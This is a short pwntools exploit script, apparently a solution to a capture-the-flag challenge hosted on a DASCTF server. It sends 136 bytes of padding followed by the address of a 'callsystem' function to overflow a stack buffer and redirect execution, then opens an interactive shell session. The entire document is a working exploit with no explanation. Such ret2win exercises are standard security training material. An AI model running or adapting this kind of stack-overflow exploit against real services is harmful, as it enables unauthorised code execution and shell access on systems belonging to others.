from pwn import *
context(arch = 'amd64', os = 'linux', log_level = 'debug')

# callsystem	.text	0000000000400596	00000010	00000008		R	.	.	.	.	.	B	.	.	.

p = remote("51154280cd58fbe6bcc94ed5.tcp-ctf2.dasctf.com", 9999, ssl=True, sni="51154280cd58fbe6bcc94ed5.tcp-ctf2.dasctf.com")
payload = flat(b'a' * (128 + 0x8), p64(0x400596))
p.sendline(payload)
p.interactive()